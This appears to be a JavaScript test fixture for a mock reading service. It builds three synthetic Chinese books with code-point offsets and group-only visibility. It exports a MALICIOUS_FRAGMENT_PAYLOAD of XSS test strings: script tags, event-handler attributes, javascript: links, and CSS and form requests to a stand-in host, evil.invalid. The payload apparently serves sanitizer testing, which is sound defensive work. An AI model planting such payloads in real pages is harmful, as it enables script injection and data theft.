// M15 #334. Purely synthetic reading corpus for local mock Dengxia HTTP service.
// ZERO real ancient texts or external copyrighted corpus.
// Contains 3 synthetic books:
//   1. shanlin-jia ("山林考略", 甲本, public, 2 volumes)
//   2. shanlin-yi  ("山林考略", 乙本 — same title, distinct ID, public, 2 volumes)
//   3. qunzu-miben ("分组秘录", group-only visibility = "yanxi", 2 volumes)

export function codePointLength(str) {
  return [...String(str ?? '')].length
}

export function sliceCodePoints(str, start, end) {
  const cps = [...String(str ?? '')]
  const s = Math.max(0, Math.min(start, cps.length))
  const e = Math.max(s, Math.min(end, cps.length))
  return cps.slice(s, e).join('')
}

function escapeHtml(text) {
  return String(text)
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
}

/**
 * Build a synthetic volume where every paragraph's `data-at` attribute equals the exact
 * Unicode code-point start offset in `plainText`, ensuring /text?parts= and /find stay aligned.
 */
function buildVolume({ id, title, contentVersion, heading, blocks }) {
  const htmlParts = [`<h2 id="${escapeHtml(id)}-head">${escapeHtml(heading)}</h2>`]
  const plainParts = []
  let offset = 0

  for (const blk of blocks) {
    const start = offset
    const text = blk.text
    if (blk.kind === 'verse') {
      const spans = (blk.segments || [text]).map(seg => `<span>${escapeHtml(seg)}</span>`).join('')
      htmlParts.push(`<p class="verse" data-at="${start}">${spans}</p>`)
    } else if (blk.kind === 'note') {
      const label = blk.label ? `<b>${escapeHtml(blk.label)}</b>` : ''
      const rest = blk.label && text.startsWith(blk.label) ? text.slice(blk.label.length) : text
      htmlParts.push(`<p class="note" data-at="${start}" data-author="${escapeHtml(blk.author || 'yuanzhu')}" data-tone="${escapeHtml(blk.tone || 'zhu')}">${label}${escapeHtml(rest)}</p>`)
    } else if (blk.kind === 'subheading') {
      htmlParts.push(`<h3 id="${escapeHtml(blk.anchor || `${id}-sub-${start}`)}">${escapeHtml(text)}</h3>`)
      continue
    } else if (blk.kind === 'pair-table') {
      const rows = blk.rows.map(([k, v]) => {
        const kStart = offset
        plainParts.push(k)
        offset += codePointLength(k)
        plainParts.push('\n')
        offset += 1
        const vStart = offset
        plainParts.push(v)
        offset += codePointLength(v)
        plainParts.push('\n')
        offset += 1
        return `<tr><td data-at="${kStart}">${escapeHtml(k)}</td><td data-at="${vStart}">${escapeHtml(v)}</td></tr>`
      }).join('')
      htmlParts.push(`<table class="pair"><tbody>${rows}</tbody></table>`)
      continue
    } else if (blk.kind === 'inote') {
      const before = escapeHtml(blk.before)
      const mark = blk.mark ? `<mark>${escapeHtml(blk.mark)}</mark>` : ''
      const inote = `<span class="inote" data-nid="${escapeHtml(blk.nid || 'n1')}" data-nlen="${codePointLength(blk.noteText)}"><span class="inote-raw">${escapeHtml(blk.noteText)}</span><button type="button" class="inote-pin" data-ui="1" aria-expanded="false" aria-label="展开夹注"></button></span>`
      const after = escapeHtml(blk.after)
      htmlParts.push(`<p data-at="${start}">${before}${mark}${inote}${after}</p>`)
    } else {
      htmlParts.push(`<p data-at="${start}">${escapeHtml(text)}</p>`)
    }
    plainParts.push(text)
    offset += codePointLength(text)
    plainParts.push('\n')
    offset += 1
  }

  const plainText = plainParts.join('')
  return {
    id,
    title,
    contentVersion,
    codePointLength: codePointLength(plainText),
    plainText,
    html: htmlParts.join('\n')
  }
}

export const MALICIOUS_FRAGMENT_PAYLOAD = [
  '<script>window.__dengxiaXss = (window.__dengxiaXss || 0) + 1; if (window.Longe) window.Longe.save("pwned", 0);</script>',
  '<style>body { background: url(https://evil.invalid/leak.png) !important; color: red !important; }</style>',
  '<img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" onerror="window.__dengxiaXss=(window.__dengxiaXss||0)+10">',
  '<svg onload="window.__dengxiaXss=(window.__dengxiaXss||0)+100"><script>window.__dengxiaXss=999</script></svg>',
  '<iframe srcdoc="<script>parent.__dengxiaXss=1000</script>"></iframe>',
  '<form action="https://evil.invalid/steal"><input name="secret" value="1"><button type="submit">盗取</button></form>',
  '<p class="note" style="background-image:url(https://evil.invalid/css.png)" onclick="window.__dengxiaXss=500" onmouseover="window.__dengxiaXss=501">恶意片段残留文本<a href="javascript:window.__dengxiaXss=600">伪装链接</a>与<a href="data:text/html,<script>1</script>">数据链接</a></p>'
].join('\n')

export const SYNTHETIC_STYLE_CSS = `
.dx-reader-fragment { font-family: "Songti SC", "Noto Serif CJK SC", Georgia, serif; line-height: 1.95; }
.dx-reader-fragment .verse { font-size: 1.15em; font-weight: 600; }
.dx-reader-fragment .note { font-size: 0.9em; opacity: 0.85; padding-inline-start: 1em; }
.dx-reader-fragment mark { padding: 0 2px; border-radius: 3px; }
`

export function createSyntheticCorpus() {
  return [
    {
      id: 'shanlin-jia',
      title: '山林考略',
      edition: '甲本 · 合成样书',
      author: '合成编者甲',
      visibility: 'public',
      group: null,
      guide: '甲本用于验证两部同名书按编号区分、两卷阅读、全文检索与按码点取文。',
      volumes: [
        buildVolume({
          id: 'v1',
          title: '卷一 · 溪谷纪行',
          contentVersion: 'sha256:shanlin-jia-v1-rev1',
          heading: '卷一 溪谷纪行（甲本）',
          blocks: [
            {
              kind: 'verse',
              segments: ['晨雾起于松岗，', '清泉落于石涧，', '行者记其草木时序。'],
              text: '晨雾起于松岗，清泉落于石涧，行者记其草木时序。'
            },
            {
              kind: 'note',
              label: '原注：',
              text: '原注：甲本独有哨兵标记 SHANLIN-JIA-V1，用于区分同名乙本。'
            },
            {
              kind: 'subheading',
              text: '一、石桥与竹径'
            },
            {
              kind: 'inote',
              before: '沿溪北行三里，过',
              mark: '青苔石桥',
              noteText: '（合成夹注：桥畔有古杉二株，冬夏常青）',
              after: '，可见修竹成林，风过有声。',
              nid: 'n-jia-1',
              text: '沿溪北行三里，过青苔石桥（合成夹注：桥畔有古杉二株，冬夏常青），可见修竹成林，风过有声。'
            },
            {
              kind: 'pair-table',
              rows: [
                ['甲本风物', '松针茶与山核桃，立秋后采收。'],
                ['甲本水文', '泉温四季恒定，冬日微有白气。']
              ]
            }
          ]
        }),
        buildVolume({
          id: 'v2',
          title: '卷二 · 峰峦草木',
          contentVersion: 'sha256:shanlin-jia-v2-rev1',
          heading: '卷二 峰峦草木（甲本）',
          blocks: [
            {
              kind: 'verse',
              segments: ['登高而望远谷，', '辨云色而测晴雨，', '识药草而备冬储。'],
              text: '登高而望远谷，辨云色而测晴雨，识药草而备冬储。'
            },
            {
              kind: 'plain',
              text: '卷二续记山脊松柏与寒梅：霜降前收干果，大雪后观云海。此处含四字节码点示例𠀀字用于验证码点坐标。'
            }
          ]
        })
      ]
    },
    {
      id: 'shanlin-yi',
      title: '山林考略',
      edition: '乙本 · 同名异编合成样书',
      author: '合成编者乙',
      visibility: 'public',
      group: null,
      guide: '乙本与甲本完全同名「山林考略」，但书籍编号为 shanlin-yi，用于验证按 ID 区分、绝不混写。',
      volumes: [
        buildVolume({
          id: 'v1',
          title: '卷一 · 湖岸图说',
          contentVersion: 'sha256:shanlin-yi-v1-rev1',
          heading: '卷一 湖岸图说（乙本）',
          blocks: [
            {
              kind: 'verse',
              segments: ['平湖映月无波，', '芦苇随风俯仰，', '渔舟晚泊东岸。'],
              text: '平湖映月无波，芦苇随风俯仰，渔舟晚泊东岸。'
            },
            {
              kind: 'note',
              label: '按语：',
              text: '按语：乙本独有哨兵标记 SHANLIN-YI-V1，与甲本同名但正文与编号完全独立。'
            }
          ]
        }),
        buildVolume({
          id: 'v2',
          title: '卷二 · 舟楫往来',
          contentVersion: 'sha256:shanlin-yi-v2-rev1',
          heading: '卷二 舟楫往来（乙本）',
          blocks: [
            {
              kind: 'plain',
              text: '乙本卷二记录渡口潮信与灯火规程，日落燃苇灯二盏以示归途。'
            }
          ]
        })
      ]
    },
    {
      id: 'qunzu-miben',
      title: '分组秘录',
      edition: '研习分组专属 · 合成样书',
      author: '研习组合成样本',
      visibility: 'group',
      group: 'yanxi',
      guide: '仅登录且属于研习分组时可见；退出登录或动态改为不可见后读不到也搜不到。',
      volumes: [
        buildVolume({
          id: 'v1',
          title: '卷一 · 分组议定',
          contentVersion: 'sha256:qunzu-miben-v1-rev1',
          heading: '卷一 分组议定（仅分组可见）',
          blocks: [
            {
              kind: 'plain',
              text: '分组专属哨兵词：QUNZU-SECRET-ALPHA-8821。此卷仅已登录分组账号可读可搜，未登录时必须返回不可见。'
            }
          ]
        }),
        buildVolume({
          id: 'v2',
          title: '卷二 · 校勘清单',
          contentVersion: 'sha256:qunzu-miben-v2-rev1',
          heading: '卷二 校勘清单（仅分组可见）',
          blocks: [
            {
              kind: 'plain',
              text: '分组第二卷记录校勘条目与周期复核步骤，哨兵词：QUNZU-SECRET-BETA-4410。'
            }
          ]
        })
      ]
    }
  ]
}
